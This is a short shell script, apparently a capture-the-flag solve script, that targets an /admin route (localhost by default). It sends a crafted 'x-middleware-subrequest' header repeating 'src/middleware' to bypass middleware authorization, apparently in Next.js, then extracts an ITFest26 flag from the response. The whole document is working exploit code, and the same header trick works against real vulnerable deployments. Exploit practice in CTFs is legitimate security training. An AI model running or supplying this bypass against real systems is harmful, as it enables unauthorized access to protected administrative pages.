#!/bin/sh
set -e
TARGET="${1:-http://localhost:3000}"
NAME="src/middleware"
BYPASS="$NAME:$NAME:$NAME:$NAME:$NAME"
curl -s "$TARGET/admin" -H "x-middleware-subrequest: $BYPASS" | grep -oE 'ITFest26\{[^}]*\}'
